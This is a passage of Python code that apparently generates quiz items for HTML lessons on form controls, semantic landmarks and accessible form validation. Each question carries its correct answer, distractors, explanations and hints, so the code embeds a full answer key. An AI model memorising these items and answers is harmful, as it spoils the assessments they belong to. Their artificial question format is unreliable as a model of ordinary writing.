         "<input type=\"tel\" autocomplete=\"tel\">",
         ["<input type=\"number\"> for phone",
          "<input type=\"text\" pattern strict as only validation",
          "<input type=\"email\">"]),
        ("username for login",
         "<input autocomplete=\"username\">",
         ["<input autocomplete=\"name\"> as username token",
          "<input type=\"email\" always", "No autocomplete"]),
        ("submit button",
         "<button type=\"submit\">Subscribe</button>",
         ["<div onclick>Subscribe</div>", "<a href=\"#\">Subscribe</a> as submit",
          "<input type=\"button\"> without handler as submit"]),
    ]
    for i, (goal, correct, wrong) in enumerate(goals):
        b.mc(L, "mc-pick-input", f"Best markup for {goal}?", correct,
             wrong, f"The markup is: {correct}.",
             "Type, label, autocomplete together.", df(idx, i + 3))
    # -- mc facts
    b.facts(L, "mc-form-facts", [
        ("required attribute…",
         "blocks submission when the control is empty (native validation)",
         ["styles the field red", "sends data to server",
          "makes label bold"]),
        ("Placeholder text…",
         "is a hint, not a label; disappears on input",
         ["replaces label", "is submitted as value",
          "validates input"]),
        ("name attribute purpose:",
         "key under which the control's value is submitted",
         ["accessible name", "CSS selector only",
          "validation rule"]),
        ("id attribute purpose in forms:",
         "label association and scripting hooks",
         ["submission key", "validation", "autofill token"]),
        ("autocomplete tokens help…",
         "browsers/password managers fill correct data",
         ["server validation", "styling", "submission method"]),
        ("Native validation must be backed by…",
         "server-side validation (client checks can be bypassed)",
         ["more placeholders", "JavaScript only",
          "CSS :invalid alone"]),
        ("button element default type inside a form is…",
         "submit",
         ["button", "reset", "menu"]),
        ("fieldset/legend group…",
         "related controls with a group label (e.g. radio group)",
         ["page sections", "navigation", "table rows"]),
    ])
    # -- scenarios
    b.scenarios(L, "mc-scenarios", [
        ("Users mistype emails and never get confirmation. Add…",
         "type=email validation, clear error messages, confirmation step/server check",
         ["Placeholder only", "Password field",
          "Disable submit"]),
        ("Password manager doesn't fill login form. Likely missing…",
         "autocomplete username/current-password and proper form semantics",
         ["type=text password", "Placeholder labels",
          "JavaScript submit"]),
        ("Mobile users get full keyboard for a PIN field. Add…",
         "inputmode=numeric (and autocomplete one-time-code if OTP)",
         ["type=number with spinners as ideal PIN",
          "pattern only", "readonly"]),
        ("Label clicking doesn't focus the field. Check…",
         "for/id match or wrapping label",
         ["CSS cursor", "z-index", "tabindex"]),
        ("Form submits empty email despite required. Because…",
         "novalidate or JS submission bypassing validation; server must check",
         ["required is decorative", "email type disables required",
          "placeholder counts as value"]),
        ("Error messages only in red text. Accessibility fix?",
         "Text errors linked via aria-describedby, not color alone",
         ["Brighter red", "Bold errors only",
          "Title attribute"]),
        ("Long form abandonment: design help?",
         "Group with fieldset, clear labels, inline validation, progress for multi-step",
         ["Remove labels", "All fields required",
          "Placeholder-only design"]),
    ])
    # -- tf
    b.truths(L, "tf-forms", [
        ("type=email provides built-in syntax validation.", True,
         "Native constraint validation.", "Built-in check.", 1),
        ("Placeholder can replace a label.", False,
         "Labels are required for accessibility.", "Label required.", 2),
        ("Only named controls submit values.", True,
         "Successful controls.", "Name is the key.", 2),
        ("Default form method is GET.", True,
         "Query string submission.", "GET default.", 1),
        ("Disabled controls are submitted.", False,
         "Disabled controls are skipped.", "Skipped when disabled.", 2),
        ("autocomplete helps password managers.", True,
         "Correct tokens matter.", "Autofill tokens.", 2),
        ("Client validation replaces server validation.", False,
         "Server must re-validate.", "Server checks too.", 2),
        ("button defaults to type=submit in forms.", True,
         "Careful with cancel buttons.", "Submit default.", 2),
    ])
    # -- bug
    bugs = [
        ("<label>Email</label><input type=\"email\" id=\"email\">",
         "Associate label: for=\"email\" or wrap the input",
         ["Add placeholder", "Quote Email", "Add name"],
         "Unassociated label.", "for/id match."),
        ("<input type=\"email\" placeholder=\"Email\" required> /* no label */",
         "Add a real label element",
         ["Placeholder is enough", "Add title as label",
          "Remove required"],
         "Placeholder isn't a label.", "Real label."),
        ("<form><input type=\"email\" id=\"email\"><button>Join</button></form> /* email missing in submission */",
         "Add name=\"email\"; id alone doesn't submit",
         ["Add placeholder", "Change button type",
          "Quote email"],
         "Missing name attribute.", "Name submits."),
        ("<button>Cancel</button> /* inside form, submits unexpectedly */",
         "Set type=\"button\" for non-submit buttons",
         ["Remove button", "Add onclick prevent as semantic fix",
          "Quote Cancel"],
         "Default submit type.", "Explicit button type."),
        ("<input type=\"text\" name=\"email\" autocomplete=\"email\">",
         "Use type=\"email\" for validation and keyboard",
         ["Add pattern as complete replacement",
          "Quote email", "Remove autocomplete"],
         "Wrong input type.", "Email type."),
        ("<label for=\"email\">Email</label><input id=\"email\" type=\"email\" name=\"email\" autocomplete=\"email\" required>",
         "Nothing is wrong; labeled, named, autofill-ready email field",
         ["Label needs wrapping too", "required invalid",
          "autocomplete invalid"],
         "Valid field.", "Verify before fixing."),
        ("<input type=\"password\" autocomplete=\"off\"> /* login form */",
         "Use autocomplete=\"current-password\" to support password managers",
         ["off is best practice for login", "type=text",
          "Remove name"],
         "Blocking managers harms security/usability.",
         "Support managers."),
        ("<form novalidate><input type=\"email\" required></form> /* expecting native validation */",
         "Remove novalidate or implement equivalent JS+server validation with accessible errors",
         ["Add placeholder", "Quote email", "Change type"],
         "novalidate disables native checks.", "Validation disabled."),
    ]
    for i, (code, correct, wrong, expl, hint) in enumerate(bugs):
        b.bug(L, "bug-fix", "What is the fix for this HTML?", code,
              correct, wrong, expl, hint, df(idx, i + 5))


def lesson7(b, L):
    idx = 6
    # -- output: landmark identification
    for i in range(9):
        variant = i % 4
        if variant == 0:
            code = ("<body>\n  <header>Site header</header>\n"
                    "  <main>Article</main>\n  <footer>Site footer</footer>\n</body>")
            correct, wrong = ("header=banner, main=main, footer=contentinfo landmarks",
                              ["All generic regions", "header is heading",
                               "footer is navigation"])
            expl = "Top-level header/footer map to banner/contentinfo."
        elif variant == 1:
            code = ("<article>\n  <header><h2>Post</h2></header>\n"
                    "  <p>Body</p>\n  <footer>By Ana</footer>\n</article>")
            correct, wrong = ("Article header/footer are not page banner/contentinfo",
                              ["Two banners on page", "Invalid nesting",
                               "Footer becomes contentinfo"])
            expl = "Header/footer inside article are scoped."
        elif variant == 2:
            code = ("<main>\n  <article>Post</article>\n"
                    "  <aside>Related links</aside>\n</main>")
            correct, wrong = ("Main landmark containing article and complementary aside",
                              ["Aside is navigation", "Two mains",
                               "Invalid aside in main"])
            expl = "Aside is complementary content."
        else:
            code = ("<nav aria-label=\"Primary\">Links</nav>\n"
                    "<nav aria-label=\"Footer\">Links</nav>")
            correct, wrong = ("Two navigation landmarks distinguished by labels",
                              ["Invalid duplicate nav", "One landmark merged",
                               "Labels ignored"])
            expl = "Multiple navs need distinguishing labels."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-landmarks", code, correct, D(correct, wrong),
                 expl, "Landmark mapping.", df(idx, i),
                 text="What landmarks/structure result?")
    # -- output: main uniqueness / skip link
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = "<main>One</main>\n<main>Two</main>"
            correct, wrong = ("Invalid/confusing: only one visible main per page",
                              ["Two main landmarks is fine",
                               "Second main hidden automatically",
                               "Mains merge"])
            expl = "One main landmark per page."
        elif variant == 1:
            code = ("<a class=\"skip-link\" href=\"#main\">Skip to content</a>\n"
                    "<nav>...</nav>\n<main id=\"main\">Content</main>")
            correct, wrong = ("Keyboard users can bypass navigation to main content",
                              ["Decorative link", "Mouse-only shortcut",
                               "Invalid fragment"])
            expl = "Skip links aid keyboard navigation."
        elif variant == 2:
            code = ("<div id=\"main\">Content</div>")
            correct, wrong = ("No main landmark; div id doesn't create semantics",
                              ["Main landmark via id", "Role implied",
                               "Invalid div"])
            expl = "Semantics come from elements/roles, not ids."
        else:
            code = ("<main>\n  <h1>Title</h1>\n  <p>Intro</p>\n</main>")
            correct, wrong = ("Main landmark with top heading and intro",
                              ["Banner landmark", "Article landmark",
                               "No landmark without nav"])
            expl = "Main contains primary content."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-main-rules", code, correct, D(correct, wrong),
                 expl, "Main landmark rules.", df(idx, i + 2),
                 text="What is the result?")
    # -- output: semantic vs generic
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<article>\n  <h2>Recipe</h2>\n  <p>Steps...</p>\n"
                    "  <time datetime=\"2026-01-05\">Jan 5</time>\n</article>")
            correct, wrong = ("Self-contained article with machine-readable date",
                              ["Generic section", "Invalid time",
                               "Navigation"])
            expl = "article + time semantics."
        elif variant == 1:
            code = ("<section aria-labelledby=\"features-h\">\n"
                    "  <h2 id=\"features-h\">Features</h2>\n</section>")
            correct, wrong = ("Labeled region landmark named Features",
                              ["Unlabeled section is also region always",
                               "Main landmark", "Invalid aria"])
            expl = "Named sections become region landmarks."
        elif variant == 2:
            code = ("<address>\n  Contact <a href=\"mailto:a@b.co\">"
                    "a@b.co</a>\n</address>")
            correct, wrong = ("Contact information for the page/article author",
                              ["Postal address only, email invalid",
                               "Navigation", "Footer landmark"])
            expl = "address = contact info."
        else:
            code = ("<details>\n  <summary>More info</summary>\n"
                    "  <p>Hidden until opened</p>\n</details>")
            correct, wrong = ("Native disclosure widget, collapsed by default",
                              ["Always expanded", "Modal dialog",
                               "Invalid without JS"])
            expl = "details/summary native disclosure."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-semantic-elements", code, correct,
                 D(correct, wrong), expl, "Semantic element meanings.",
                 df(idx, i + 4), text="What does this markup convey?")
    # -- output: time / data elements
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = "<time datetime=\"2026-12-26\">Dec 26, 2026</time>"
            correct, wrong = ("Human date with machine-readable datetime value",
                              ["Countdown timer", "Invalid format",
                               "Time only"])
            expl = "time datetime attribute."
        elif variant == 1:
            code = "<data value=\"42\">forty-two</data>"
            correct, wrong = ("Machine-readable value 42 with human text",
                              ["Variable definition", "Table cell",
                               "Invalid element"])
            expl = "data element pairs value with text."
        elif variant == 2:
            code = "<abbr title=\"HyperText Markup Language\">HTML</abbr>"
            correct, wrong = ("Abbreviation with expansion in title",
                              ["Link to definition", "Heading",
                               "Invalid title use"])
            expl = "abbr title expansion (limited AT support)."
        else:
            code = "<p>Press <kbd>Ctrl</kbd> + <kbd>S</kbd> to save.</p>"
            correct, wrong = ("Keyboard input notation",
                              ["Code output", "Sample output",
                               "Variable names"])
            expl = "kbd = keyboard input."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-inline-semantics", code, correct,
                 D(correct, wrong), expl, "Inline semantics.",
                 df(idx, i + 1), text="What does this markup convey?")
    # -- mc: semantic elements
    rows = [
        ("<main>", "primary content of the page (one visible)",
         ["navigation", "sidebar", "header"]),
        ("<nav>", "major navigation links landmark",
         ["any link list anywhere required", "main content",
          "footer only"]),
        ("<article>", "self-contained composition",
         ["any section", "sidebar", "heading group"]),
        ("<section>", "thematic grouping, usually with heading",
         ["generic wrapper always", "main content",
          "article replacement always"]),
        ("<aside>", "tangentially related/complementary content",
         ["main content", "navigation", "footer"]),
        ("<header>", "introductory content/banner when top-level",
         ["heading element", "head element", "table header"]),
        ("<footer>", "closing content/contentinfo when top-level",
         ["footing text only", "navigation", "aside"]),
        ("<figure>", "self-contained media with optional caption",
         ["image only", "table", "form group"]),
    ]
    for i, (term, correct, wrong) in enumerate(rows):
        b.mc(L, "mc-semantic-elements", f"{term} represents…", correct,
             wrong, f"{term}: {correct}.", "Landmark/sectioning meanings.",
             df(idx, i))
    # -- mc pick
    goals = [
        ("primary page content", "<main>",
         ["<div id=main>", "<section> as main landmark",
          "<article> always"]),
        ("site navigation", "<nav> with list of links",
         ["<div class=nav>", "<menu> required",
          "<header> alone"]),
        ("blog post in a feed", "<article> per post",
         ["<section> per post always", "<div> per post",
          "<main> per post"]),
        ("sidebar related links", "<aside>",
         ["<nav> always", "<footer>", "<main>"]),
        ("page banner", "<header> at top level",
         ["<h1> alone as banner", "<head>", "<div class=header>"]),
        ("copyright/footer info", "<footer> at top level",
         ["<aside>", "<small> alone as landmark",
          "<address> always"]),
        ("thematic chapter with heading", "<section> with heading",
         ["<div>", "<article> always", "<nav>"]),
        ("skip navigation link", "<a href=\"#main\">Skip to content</a> as first focusable",
         ["Hidden link with display none always",
          "Button with JS only", "Footer link"]),
    ]
    for i, (goal, correct, wrong) in enumerate(goals):
        b.mc(L, "mc-pick-semantic", f"Best markup for {goal}?", correct,
             wrong, f"The markup is {correct}.",
             "Landmarks aid navigation.", df(idx, i + 3))
    # -- mc facts
    b.facts(L, "mc-landmark-facts", [
        ("Landmarks help users…",
         "jump to page regions with assistive tech",
         ["style faster", "rank higher automatically",
          "validate HTML"]),
        ("Only one visible <main> because…",
         "it identifies the unique primary content",
         ["browser limit", "CSS requirement",
          "SEO rule only"]),
        ("Multiple nav landmarks should…",
         "have distinguishing aria-labels",
         ["be merged", "use headings only",
          "be hidden"]),
        ("section becomes a region landmark when…",
         "it has an accessible name (aria-label/labelledby)",
         ["always", "it contains a heading only in all AT",
          "it has a class"]),
        ("Semantic HTML benefits include…",
         "accessibility, maintainability, reader modes, SEO understanding",
         ["guaranteed ranking", "smaller files always",
          "no CSS needed"]),
        ("div/span are appropriate when…",
         "no semantic element fits; purely for styling/scripting hooks",
         ["never", "always instead of semantics",
          "for headings"]),
        ("role attributes should…",
         "supplement, not duplicate, native semantics (first rule of ARIA)",
         ["replace elements", "be added to every div",
          "define layout"]),
        ("header inside article is…",
         "article intro, not page banner",
         ["second banner", "invalid", "main landmark"]),
    ])
    # -- scenarios
    b.scenarios(L, "mc-scenarios", [
        ("Screen reader users can't find main content quickly. Add…",
         "main landmark and skip link",
         ["More divs", "ARIA on every div",
          "Headings only"]),
        ("Page built from divs with classes header/nav/main/footer. "
         "Refactor to…",
         "Semantic landmark elements",
         ["Keep divs, add roles duplicating semantics everywhere as first choice",
          "Tables", "Iframes"]),
        ("Two navs (primary + breadcrumb) announced identically. Fix?",
         "aria-label each nav distinctly",
         ["Remove one nav", "Add headings inside nav only",
          "Hide breadcrumb"]),
        ("Article cards in a list: markup?",
         "ul > li > article, or article elements with headings",
         ["div cards only", "table rows",
          "main per card"]),
        ("Sidebar inside main versus outside: semantics?",
         "Aside can be inside main if related to main content; complementary landmark either way",
         ["Aside must be outside main always",
          "Aside becomes nav inside main",
          "Invalid inside main"]),
        ("Footer nav and copyright: structure?",
         "footer landmark containing nav (labeled) and small print",
         ["aside", "main", "header"]),
        ("Semantic refactor risk: changing div to section without heading…",
         "may add unlabeled region noise; ensure heading/label",
         ["always improves", "breaks CSS only",
          "invalidates page"]),
    ])
    # -- tf
    b.truths(L, "tf-semantic", [
        ("One visible main per page.", True,
         "Unique primary content.", "Single main.", 2),
        ("nav is a landmark.", True,
         "Navigation landmark.", "Landmark.", 1),
        ("header always means banner.", False,
         "Scoped headers aren't banners.", "Context matters.", 3),
        ("article is self-contained content.", True,
         "Independent composition.", "Self-contained.", 2),
        ("div id=main creates a main landmark.", False,
         "Element/role creates semantics.", "Not by id.", 2),
        ("Skip links help keyboard users bypass nav.", True,
         "Bypass blocks.", "Keyboard shortcut.", 2),
        ("aside is complementary content.", True,
         "Tangentially related.", "Complementary.", 2),
        ("Semantic elements replace the need for headings.", False,
         "Headings still structure content.", "Both needed.", 2),
    ])
    # -- bug
    bugs = [
        ("<div class=\"main\">Content</div>",
         "Use <main> for the primary content landmark",
         ["Add role=main to div as preferred over native element",
          "Quote main", "Use section"],
         "Div soup landmark.", "Native main."),
        ("<main>One</main><main>Two</main>",
         "Keep one main; make the other article/section",
         ["Hide second with CSS as complete fix",
          "Quote text", "Add nav"],
         "Duplicate main.", "Single main."),
        ("<nav>Links</nav><nav>More links</nav> /* indistinguishable */",
         "Add aria-label to each nav",
         ["Remove one nav", "Add headings only",
          "Quote links"],
         "Unlabeled landmarks.", "Label navs."),
        ("<section><p>Content without heading</p></section>",
         "Add a heading or use div if no thematic grouping",
         ["Add aria-hidden", "Quote content",
          "Use article always"],
         "Section needs heading/label.", "Heading for section."),
        ("<article><main>Post</main></article>",
         "Main shouldn't nest in article; restructure landmarks",
         ["Add nav", "Quote Post", "Use div"],
         "Landmark nesting.", "Main at top level."),
        ("<header><nav aria-label=\"Primary\">...</nav></header><main id=\"main\">...</main>",
         "Nothing is wrong; banner, labeled nav, main",
         ["Nav can't be in header", "Main needs heading",
          "Header invalid"],
         "Valid structure.", "Verify before fixing."),
        ("<a href=\"#main\" style=\"display:none\">Skip</a>",
         "Skip link must be focusable/visible on focus, not display:none",
         ["Remove link", "Quote main", "Use button"],
         "Hidden skip link useless.", "Visible on focus."),
        ("<aside><main>Content</main></aside>",
         "Main inside aside is wrong; aside is complementary, main is primary",
         ["Add heading", "Quote content", "Use section"],
         "Landmark misuse.", "Primary versus complementary."),
    ]
    for i, (code, correct, wrong, expl, hint) in enumerate(bugs):
        b.bug(L, "bug-fix", "What is the fix for this HTML?", code,
              correct, wrong, expl, hint, df(idx, i + 5))


def lesson8(b, L):
    idx = 7
    # -- output: constraint validation computed
    cases = [
        # (attrs, value, valid, reason)
        ("type=\"email\" required", "bad@", False),
        ("type=\"number\" min=\"1\" max=\"10\" required", "15", False),
        ("type=\"number\" min=\"1\" max=\"10\" required", "5", True),
        ("type=\"text\" required minlength=\"3\"", "ab", False),
        ("type=\"text\" pattern=\"[A-Z]{3}\" required", "abc", False),
        ("type=\"text\" pattern=\"[A-Z]{3}\" required", "ABC", True),
        ("type=\"url\" required", "example.com", False),
        ("type=\"url\" required", "https://example.com", True),
        ("type=\"text\" required", "", False),
    ]
    for i in range(9):
        attrs, value, valid = cases[i % len(cases)]
        code = (f"<form>\n  <label>Field "
                f"<input {attrs} value=\"{value}\"></label>\n"
                f"  <button>Submit</button>\n</form>")
        correct = "Valid: submission proceeds" if valid else \
            "Invalid: browser blocks and reports the constraint"
        wrong = ["Invalid: browser blocks and reports the constraint"
                 if valid else "Valid: submission proceeds",
                 "Server-only validation; browser ignores constraints",
                 "Valid because value attribute bypasses validation"]
        b.output(L, "out-constraint", code, correct, D(correct, wrong),
                 "Native constraints (type, required, min/max, minlength, "
                 "pattern) are checked on submit; pattern is implicitly "
                 "anchored to the whole value.",
                 "Test value against each constraint.", df(idx, i),
                 text="On submit, what happens?")
    # -- output: validity states / pseudo-classes
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("input:invalid { border-color: red; }\n"
                    "<!-- required email field, empty, page just loaded -->")
            correct, wrong = ("Red border immediately (empty required is :invalid before interaction)",
                              ["No styling until submit",
                               ":invalid only after typing",
                               "Green border"])
            expl = ":invalid applies from load; :user-invalid waits for " \
                   "interaction."
        elif variant == 1:
            code = ("input:user-invalid { border-color: red; }\n"
                    "<!-- required email, empty, untouched -->")
            correct, wrong = ("No red border yet; applies after user interaction/submit attempt",
                              ["Red immediately", "Never applies",
                               "Applies on hover"])
            expl = ":user-invalid is interaction-aware."
        elif variant == 2:
            code = ("<input type=\"email\" required "
                    "aria-describedby=\"email-err\">\n"
                    "<p id=\"email-err\">Enter a valid email</p>")
            correct, wrong = ("Error text programmatically associated with the field",
                              ["Error is visual only",
                               "aria-describedby labels the field",
                               "Invalid attribute"])
            expl = "aria-describedby links description/error text."
        else:
            code = ("<input type=\"text\" required aria-required=\"true\">")
            correct, wrong = ("Redundant: native required already conveys it; aria-required unnecessary",
                              ["Both required for validity",
                               "aria-required enables validation",
                               "Invalid combination"])
            expl = "Native required implies aria-required."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-validity-states", code, correct,
                 D(correct, wrong), expl,
                 "Validation UX states.", df(idx, i + 2),
                 text="What is the result?")
    # -- output: label + description association
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<label for=\"pw\">Password</label>\n"
                    "<input id=\"pw\" type=\"password\" "
                    "aria-describedby=\"pw-hint\">\n"
                    "<p id=\"pw-hint\">At least 12 characters</p>")
            correct, wrong = ("Name 'Password', description 'At least 12 characters'",
                              ["Name from hint", "No name",
                               "Description is the label"])
            expl = "Label names; describedby describes."
        elif variant == 1:
            code = ("<fieldset>\n  <legend>Delivery speed</legend>\n"
                    "  <label><input type=\"radio\" name=\"ship\" "
                    "value=\"std\"> Standard</label>\n"
                    "  <label><input type=\"radio\" name=\"ship\" "
                    "value=\"exp\"> Express</label>\n</fieldset>")
            correct, wrong = ("Radio group labeled 'Delivery speed' by legend",
                              ["Ungrouped radios", "Legend is a heading only",
                               "Invalid fieldset"])
            expl = "fieldset/legend groups controls."
        elif variant == 2:
            code = ("<label for=\"country\">Country</label>\n"
                    "<select id=\"country\" name=\"country\">\n"
                    "  <option value=\"\">Choose…</option>\n"
                    "  <option value=\"eg\">Egypt</option>\n</select>")
            correct, wrong = ("Labeled select with placeholder option",
                              ["Unlabeled select", "Invalid option",
                               "Select submits label text always"])
            expl = "Select labeling and value submission."
        else:
            code = ("<label for=\"msg\">Message</label>\n"
                    "<textarea id=\"msg\" name=\"msg\" rows=\"4\" "
                    "maxlength=\"500\"></textarea>")
            correct, wrong = ("Labeled multiline field, max 500 characters enforced",
                              ["Single-line field", "Maxlength is hint only",
                               "Invalid textarea"])
            expl = "textarea with maxlength constraint."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-form-association", code, correct,
                 D(correct, wrong), expl,
                 "Name and description association.", df(idx, i + 4),
                 text="What is the accessible result?")
    # -- output: input types validation behavior
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = "<input type=\"date\" required value=\"2026-02-30\">"
            correct, wrong = ("Invalid: Feb 30 doesn't exist; value sanitizes/validation fails",
                              ["Valid date", "Becomes Mar 2 automatically in value",
                               "Text field fallback"])
            expl = "Date inputs validate real dates."
        elif variant == 1:
            code = "<input type=\"number\" step=\"0.5\" value=\"1.3\">"
            correct, wrong = ("Step mismatch: 1.3 isn't a multiple of 0.5 from step base",
                              ["Valid", "Rounds to 1.5",
                               "Step is hint only"])
            expl = "step constraint validation."
        elif variant == 2:
            code = "<input type=\"checkbox\" required> I agree"
            correct, wrong = ("Unchecked required checkbox blocks submission",
                              ["Optional by default", "Checked by default",
                               "Required invalid on checkbox"])
            expl = "Required checkbox must be checked."
        else:
            code = ("<input type=\"file\" accept=\"image/*\" required>")
            correct, wrong = ("File picker filtered to images; required blocks empty submit",
                              ["Uploads automatically", "Accept validates server-side",
                               "Invalid accept value"])
            expl = "accept filters picker; server must verify."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-input-validation", code, correct,
                 D(correct, wrong), expl,
                 "Type-specific constraints.", df(idx, i + 1),
                 text="What is the validation result?")
    # -- mc: validation attributes
    rows = [
        ("required", "value must be present/checked to submit",
         ["field is highlighted", "label is bold",
          "server required only"]),
        ("pattern", "regex the whole value must match",
         ["placeholder format", "input mask automatically",
          "server regex only"]),
        ("minlength/maxlength", "character count bounds for text inputs",
         ["numeric range", "file size", "label length"]),
        ("min/max", "numeric/date range bounds",
         ["text length", "file count", "label bounds"]),
        ("step", "allowed increments from step base",
         ["tab order", "spinner speed", "label step"]),
        ("aria-describedby", "links description/error text to the control",
         ["labels the control", "validates value",
          "hides error"]),
        ("aria-invalid", "communicates invalid state to AT (set when error shown)",
         ["triggers validation", "styles field",
          "blocks submit"]),
        ("novalidate on form", "disables native validation for that form",
         ["validates on server", "hides errors",
          "required attribute"]),
    ]
    for i, (term, correct, wrong) in enumerate(rows):
        b.mc(L, "mc-validation-attrs", f"{term} means…", correct, wrong,
             f"{term}: {correct}.", "Constraint vocabulary.", df(idx, i))
    # -- mc pick
    goals = [
        ("accessible error message",
         "Text error linked with aria-describedby, aria-invalid=true, focus management",
         ["Red border only", "Title attribute error",
          "Placeholder error"]),
        ("required field indication",
         "required attribute plus visible indication in label (not color alone)",
         ["Red asterisk only with no text/required",
          "Placeholder 'required'", "Bold label only"]),
        ("grouping radio buttons",
         "fieldset with legend naming the group",
         ["div with heading only", "label per radio without group name",
          "table layout"]),
        ("password requirements hint",
         "Visible hint linked via aria-describedby",
         ["Placeholder only", "Title attribute",
          "Error after failure only as complete guidance"]),
        ("preventing premature error styling",
         ":user-invalid instead of :invalid",
         [":invalid on load", "JavaScript timers",
          "Remove required"]),
        ("custom validation message",
         "setCustomValidity() with native UI, or fully custom accessible errors",
         ["title attribute as message", "placeholder message",
          "alert()"]),
        ("date of birth entry",
         "type=date or separate day/month/year fields with labels (usability dependent)",
         ["type=text placeholder only", "type=number single field",
          "select year only"]),
        ("form with many fields",
         "Grouped fieldsets, clear labels, inline errors, summary for failures",
         ["Placeholder-only compact form", "All fields required",
          "Errors only at top with no field links"]),
    ]
    for i, (goal, correct, wrong) in enumerate(goals):
        b.mc(L, "mc-pick-form-a11y", f"Best practice for {goal}?", correct,
             wrong, f"The practice: {correct}.",
             "Accessible forms by default.", df(idx, i + 3))
    # -- mc facts
    b.facts(L, "mc-form-a11y-facts", [
        ("Error identification (WCAG) requires…",
         "errors described in text, not color alone",
         ["red borders", "icons only", "shake animation"]),
        ("Focus management on submit error:",
         "move focus to error summary or first invalid field",
         ["leave focus on button always", "focus body",
          "no focus change needed"]),
        ("Labels must be…",
         "visible and programmatically associated",
         ["placeholder only", "title only", "aria-label always instead of visible"]),
        ("Autocomplete attributes support…",
         "WCAG input purpose identification and autofill",
         ["validation", "styling", "submission"]),
        ("aria-required versus required:",
         "native required is preferred; it also validates",
         ["aria-required validates", "both always needed",
          "neither needed"]),
        ("Instructions/hints should be…",
         "visible before entry and linked via aria-describedby",
         ["only after error", "in placeholder",
          "in title"]),
        ("Target size for inputs/buttons…",
         "large enough to tap (WCAG guidance ~24-44px depending on level)",
         ["any size", "text height only", "1px borders"]),
        ("CAPTCHA accessibility requires…",
         "alternatives for users who can't complete visual challenges",
         ["harder puzzles", "image only",
          "no alternative"]),
    ])
    # -- scenarios
    b.scenarios(L, "mc-scenarios", [
        ("Form errors announced nowhere for screen reader users. Fix?",
         "aria-describedby errors, aria-invalid, focus to summary/first error",
         ["Red borders", "Alert box only",
          "Title attributes"]),
        ("Required fields marked only by red asterisk. Improve?",
         "Text indication '(required)' or legend explaining asterisk plus required attribute",
         ["Bigger asterisk", "Red labels",
          "Placeholder required"]),
        ("Native validation bubbles inconsistent with design. Options?",
         "Custom validation with novalidate plus accessible inline errors (keep server checks)",
         ["Remove validation", "CSS the bubbles (not possible)",
          "Placeholder errors"]),
        ("Password field rejects paste (password managers). Fix?",
         "Allow paste; support managers with autocomplete",
         ["Block paste for security", "type=text",
          "Disable autocomplete"]),
        ("Date input confusing for known DOB. Alternative?",
         "Separate labeled day/month/year inputs with validation",
         ["Calendar picker only", "Free text no format hint",
          "Select year only"]),
        ("Long form with errors at top only. Improve?",
         "Inline errors per field plus linked summary",
         ["Top errors only", "Color only",
          "Reload with values cleared"]),
        ("Checkbox label click doesn't toggle. Check?",
         "Label association (wrap or for/id)",
         ["z-index", "cursor", "tabindex"]),
    ])
    # -- tf
    b.truths(L, "tf-form-a11y", [
        ("pattern is implicitly anchored to the whole value.", True,
         "Full match required.", "Anchored pattern.", 3),
        (":user-invalid waits for interaction.", True,
         "Unlike :invalid.", "Interaction-aware.", 3),
        ("aria-describedby links error text to a field.", True,
         "Description association.", "Linked errors.", 2),
        ("Color alone is sufficient for errors.", False,
         "Text identification required.", "Text errors.", 2),
        ("fieldset/legend labels radio groups.", True,
         "Group label semantics.", "Legend names group.", 2),
        ("Native validation replaces server validation.", False,
         "Server must re-check.", "Server checks.", 2),
        ("required checkbox must be checked to submit.", True,
         "Constraint applies.", "Must check.", 2),
        ("Placeholder is an accessible label.", False,
         "Labels required.", "Not a label.", 2),
    ])
    # -- bug
    bugs = [
        ("<label>Email</label><input id=\"email\" type=\"email\">",
         "Add for=\"email\" to the label",
         ["Add placeholder", "Quote Email", "Add name only"],
         "Unassociated label.", "for/id."),
        ("<input type=\"email\" required style=\"border-color:red\"> /* error shown by color only */",
         "Add text error linked with aria-describedby and aria-invalid",
         ["Brighter red", "Bold border", "Title error"],
         "Color-only error.", "Text errors."),
        ("<input pattern=\"[0-9]{4}\" title=\"4 digits\"> /* no label */",
         "Add a label; title is not a label substitute",
         ["Placeholder label", "Quote pattern", "Remove pattern"],
         "Missing label.", "Real label."),
        ("<fieldset><label><input type=\"radio\" name=\"s\"> Standard</label></fieldset> /* no legend */",
         "Add legend naming the group",
         ["Add heading inside fieldset as legend replacement",
          "Quote Standard", "Remove fieldset"],
         "Unlabeled group.", "Legend required."),
        ("input:invalid { border-color: red; } /* red on page load */",
         "Use :user-invalid for interaction-aware styling",
         ["Remove required", "Add novalidate as styling fix",
          "Quote invalid"],
         "Premature error styling.", "user-invalid."),
        ("<label for=\"pw\">Password</label><input id=\"pw\" type=\"password\" aria-describedby=\"hint\"><p id=\"hint\">12+ characters</p>",
         "Nothing is wrong; labeled with described hint",
         ["Hint must be placeholder", "aria-describedby labels field",
          "Password needs pattern"],
         "Valid accessible field.", "Verify before fixing."),
        ("<form novalidate><input type=\"email\" required></form> /* no JS validation */",
         "Remove novalidate or add custom accessible validation",
         ["Add placeholder", "Quote email", "Change type"],
         "Validation disabled.", "Restore validation."),
        ("<input type=\"text\" aria-label=\"Email\"> /* visible label exists elsewhere unassociated */",
         "Use visible label element associated with for/id instead of aria-label duplication",
         ["Keep both as best practice", "Remove visible label",
          "Quote Email"],
         "Visible label preferred.", "Associate label."),
    ]
    for i, (code, correct, wrong, expl, hint) in enumerate(bugs):
        b.bug(L, "bug-fix", "What is the fix for this HTML?", code,
              correct, wrong, expl, hint, df(idx, i + 5))


def _table_grid(rows):
    """rows: list of list of (label, colspan, rowspan). Returns
    {label: (row, col)} 1-based placement per HTML table model."""
    occupied = set()
    placed = {}
    for r, row in enumerate(rows):
        c = 0
        for label, colspan, rowspan in row:
